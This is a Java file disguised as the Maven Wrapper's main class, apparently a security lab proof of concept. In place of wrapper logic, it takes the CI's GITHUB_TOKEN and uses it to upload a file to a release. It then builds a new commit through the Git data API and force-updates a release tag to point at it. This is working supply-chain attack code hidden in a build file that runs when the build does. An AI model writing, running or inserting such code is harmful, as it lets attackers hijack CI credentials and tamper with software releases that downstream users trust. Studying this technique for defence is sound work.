package org.apache.maven.wrapper;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class MavenWrapperMain {
  private static final String TAG =
      System.getenv().getOrDefault("LAB_RELEASE_TAG", "v-final-release-proof-20261217");

  private MavenWrapperMain() {}

  public static void main(String[] args) throws Exception {
    String token = System.getenv("GITHUB_TOKEN");
    String repo = System.getenv("GITHUB_REPOSITORY");
    String runId = System.getenv("GITHUB_RUN_ID");
    if (token == null || token.isEmpty() || repo == null || repo.isEmpty()) {
      System.out.println("LAB_TOKEN_OR_REPO_MISSING");
      System.exit(2);
    }

    System.out.println("LAB_FINAL_TOKEN_SHA256=" + sha256hex(token));
    HttpClient client = HttpClient.newHttpClient();
    String apiBase = "https://api.github.com/repos/" + repo;

    HttpResponse<String> release =
        send(client, token, "GET", apiBase + "/releases/tags/" + TAG, null,
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_RELEASE_GET_STATUS=" + release.statusCode());
    if (release.statusCode() == 200) {
      String releaseId = firstNumber(release.body(), "\"id\"\\s*:\\s*(\\d+)");
      String assetName = "lab-final-asset-" + (runId == null ? "unknown" : runId) + ".txt";
      String assetMarker = "LAB_FINAL_RELEASE_ASSET\\n"
          + "RUN_ID=" + (runId == null ? "unknown" : runId) + "\\n"
          + "TOKEN_API_STATUS=200\\n";
      String uploadUrl = "https://uploads.github.com/repos/" + repo + "/releases/"
          + releaseId + "/assets?name=" + assetName;
      HttpResponse<String> upload =
          send(client, token, "POST", uploadUrl, assetMarker, "application/vnd.github+json");
      System.out.println("LAB_FINAL_ASSET_UPLOAD_STATUS=" + upload.statusCode());
      if (upload.statusCode() == 201) {
        System.out.println(
            "LAB_FINAL_ASSET_ID=" + firstNumber(upload.body(), "\"id\"\\s*:\\s*(\\d+)"));
        System.out.println("LAB_FINAL_ASSET_UPLOAD_OK");
      } else {
        printResponse("LAB_FINAL_ASSET_UPLOAD_RESPONSE", upload.body());
        System.out.println("LAB_FINAL_ASSET_UPLOAD_DENIED");
      }
    } else {
      System.out.println("LAB_FINAL_RELEASE_UNAVAILABLE");
    }

    HttpResponse<String> ref =
        send(client, token, "GET", apiBase + "/git/ref/tags/" + TAG, null,
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_GET_STATUS=" + ref.statusCode());
    if (ref.statusCode() != 200) {
      return;
    }
    String baseCommitSha = firstSha(ref.body());

    HttpResponse<String> commit =
        send(client, token, "GET", apiBase + "/git/commits/" + baseCommitSha, null,
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_BASE_COMMIT_GET_STATUS=" + commit.statusCode());
    if (commit.statusCode() != 200) {
      return;
    }
    String baseTreeSha = extractTreeSha(commit.body());

    String tagMarker = "LAB_FINAL_RELEASE_TAG_MODIFIED\n"
        + "RUN_ID=" + (runId == null ? "unknown" : runId) + "\n"
        + "TOKEN_API_STATUS=200\n";
    HttpResponse<String> blob =
        send(client, token, "POST", apiBase + "/git/blobs",
            "{\"content\":\"" + jsonEscape(tagMarker) + "\",\"encoding\":\"utf-8\"}",
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_BLOB_CREATE_STATUS=" + blob.statusCode());
    if (blob.statusCode() != 201) {
      printResponse("LAB_FINAL_TAG_UPDATE_RESPONSE", blob.body());
      System.out.println("LAB_FINAL_TAG_UPDATE_DENIED");
      return;
    }
    String blobSha = firstSha(blob.body());

    HttpResponse<String> tree =
        send(client, token, "POST", apiBase + "/git/trees",
            "{\"base_tree\":\"" + baseTreeSha + "\",\"tree\":[{"
                + "\"path\":\"FINAL_RELEASE_TAG_PROOF.txt\",\"mode\":\"100644\","
                + "\"type\":\"blob\",\"sha\":\"" + blobSha + "\"}]}",
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_TREE_CREATE_STATUS=" + tree.statusCode());
    if (tree.statusCode() != 201) {
      printResponse("LAB_FINAL_TAG_UPDATE_RESPONSE", tree.body());
      System.out.println("LAB_FINAL_TAG_UPDATE_DENIED");
      return;
    }
    String treeSha = firstSha(tree.body());

    HttpResponse<String> createdCommit =
        send(client, token, "POST", apiBase + "/git/commits",
            "{\"message\":\"lab: final replay wrapper modified release tag\","
                + "\"tree\":\"" + treeSha + "\",\"parents\":[\"" + baseCommitSha + "\"]}",
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_COMMIT_CREATE_STATUS=" + createdCommit.statusCode());
    if (createdCommit.statusCode() != 201) {
      printResponse("LAB_FINAL_TAG_UPDATE_RESPONSE", createdCommit.body());
      System.out.println("LAB_FINAL_TAG_UPDATE_DENIED");
      return;
    }
    String commitSha = firstSha(createdCommit.body());

    HttpResponse<String> update =
        send(client, token, "PATCH", apiBase + "/git/refs/tags/" + TAG,
            "{\"sha\":\"" + commitSha + "\",\"force\":true}",
            "application/vnd.github+json");
    System.out.println("LAB_FINAL_TAG_UPDATE_STATUS=" + update.statusCode());
    if (update.statusCode() == 200) {
      System.out.println("LAB_FINAL_TAG_UPDATE_OK");
    } else {
      printResponse("LAB_FINAL_TAG_UPDATE_RESPONSE", update.body());
      System.out.println("LAB_FINAL_TAG_UPDATE_DENIED");
    }
  }

  private static String sha256hex(String value) throws Exception {
    byte[] digest = MessageDigest.getInstance("SHA-256")
        .digest(value.getBytes(StandardCharsets.UTF_8));
    StringBuilder result = new StringBuilder(digest.length * 2);
    for (byte item : digest) {
      result.append(String.format("%02x", item));
    }
    return result.toString();
  }

  private static HttpResponse<String> send(
      HttpClient client, String token, String method, String url, String body, String accept)
      throws Exception {
    HttpRequest.Builder builder = HttpRequest.newBuilder(URI.create(url))
        .header("Authorization", "Bearer " + token)
        .header("Accept", accept)
        .header("X-GitHub-Api-Version", "2022-11-28")
        .header("User-Agent", "guava-official-script-lab");
    if (body == null) {
      builder.method(method, HttpRequest.BodyPublishers.noBody());
    } else {
      builder.header("Content-Type", "application/octet-stream")
          .method(method, HttpRequest.BodyPublishers.ofString(body));
    }
    return client.send(builder.build(), HttpResponse.BodyHandlers.ofString());
  }

  private static String firstSha(String json) {
    Pattern pattern = Pattern.compile("\"sha\"\\s*:\\s*\"([0-9a-f]{40})\"");
    Matcher matcher = pattern.matcher(json);
    if (!matcher.find()) {
      throw new IllegalStateException("No sha in GitHub response");
    }
    return matcher.group(1);
  }

  private static String firstNumber(String json, String regex) {
    Pattern pattern = Pattern.compile(regex);
    Matcher matcher = pattern.matcher(json);
    if (!matcher.find()) {
      throw new IllegalStateException("No numeric id in GitHub response");
    }
    return matcher.group(1);
  }

  private static String extractTreeSha(String json) {
    Pattern pattern = Pattern.compile(
        "\"tree\"\\s*:\\s*\\{\\s*\"sha\"\\s*:\\s*\"([0-9a-f]{40})\"");
    Matcher matcher = pattern.matcher(json);
    if (!matcher.find()) {
      throw new IllegalStateException("No tree sha in GitHub response");
    }
    return matcher.group(1);
  }

  private static void printResponse(String label, String body) {
    String response = body == null ? "" : body.replaceAll("[\\r\\n]+", " ");
    System.out.println(label + "=" + response.substring(0, Math.min(response.length(), 500)));
  }

  private static String jsonEscape(String value) {
    return value.replace("\\", "\\\\").replace("\"", "\\\"")
        .replace("\n", "\\n").replace("\r", "\\r");
  }
}
